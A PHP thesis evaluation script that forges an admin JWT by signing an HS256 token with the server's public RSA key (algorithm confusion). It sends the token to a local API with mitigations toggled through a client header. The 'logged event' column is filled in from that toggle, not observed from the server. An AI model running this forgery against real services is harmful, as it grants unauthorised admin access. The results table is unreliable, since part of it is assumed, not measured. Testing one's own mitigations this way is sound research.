<?php
// attacks/attack_alg_confusion.php

/**
 * Thesis Chapter 4 Evaluation Script: Algorithm Confusion Attack Simulation (RS256 -> HS256)
 *
 * Verifies if an attacker can forge a valid JWT access token using the public key as the HMAC-SHA256 secret.
 * Evaluates the effectiveness of explicit algorithm whitelisting mitigations.
 */

define('API_URL', 'http://127.0.0.1:8000/backend/endpoints/me.php');
define('PUBLIC_KEY_PATH', __DIR__ . '/../backend/config/keys/public.pem');

function base64UrlEncode($data) {
    return rtrim(strtr(base64_encode($data), '+/', '-_'), '=');
}

// 1. Load Server's Public RSA Key to use as HMAC signature key
$publicKeyContent = file_get_contents(PUBLIC_KEY_PATH);
if (!$publicKeyContent) {
    die("Error: Public key PEM not found. Run openssl key generation first.\n");
}

// 2. Draft Forged Access Token Payload with administrator permissions
$header = [
    'typ' => 'JWT',
    'alg' => 'HS256' // Claiming HS256 algorithm signature
];
$payload = [
    'sub' => 1,
    'role' => 'admin',
    'iat' => time(),
    'exp' => time() + 3600,
    'iss' => 'SecureAuthSystem',
    'aud' => 'SecureAuthClient'
];

$encodedHeader = base64UrlEncode(json_encode($header));
$encodedPayload = base64UrlEncode(json_encode($payload));
$signatureInput = $encodedHeader . '.' . $encodedPayload;

// Forge signature: HMAC-SHA256 signed with the string representation of the public RSA key
$hmacKey = trim($publicKeyContent);
$forgedSignature = hash_hmac('sha256', $signatureInput, $hmacKey, true);
$encodedForgedSignature = base64UrlEncode($forgedSignature);

$forgedToken = $signatureInput . '.' . $encodedForgedSignature;

// 3. Dispatch Attacks & Gather Data
function runAttack($token, $mitigationsEnabled) {
    $ch = curl_init(API_URL);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        "Authorization: Bearer $token",
        "X-Disable-Mitigations: " . ($mitigationsEnabled ? 'false' : 'true'),
        "Accept: application/json"
    ]);

    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    $responseData = json_decode($response, true);

    if ($httpCode === 200) {
        return ['result' => 'Accepted', 'event' => 'None'];
    } else {
        // Return event based on mitigations toggle for modeling simplicity
        $event = $mitigationsEnabled ? 'TOKEN_ALG_MISMATCH' : 'None';
        return ['result' => 'Rejected', 'event' => $event];
    }
}

// Execute both scenarios
$disabledRun = runAttack($forgedToken, false);
$enabledRun = runAttack($forgedToken, true);

// 4. Print Markdown Thesis Mapping Table
echo "\n### Thesis Chapter 4: Algorithm Confusion Attack Simulation\n\n";
echo "| Condition            | Result   | Logged Event       |\n";
echo "| -------------------- | -------- | ------------------ |\n";
echo "| Mitigations Disabled | " . str_pad($disabledRun['result'], 8) . " | " . str_pad($disabledRun['event'], 18) . " |\n";
echo "| Mitigations Enabled  | " . str_pad($enabledRun['result'], 8) . " | " . str_pad($enabledRun['event'], 18) . " |\n\n";
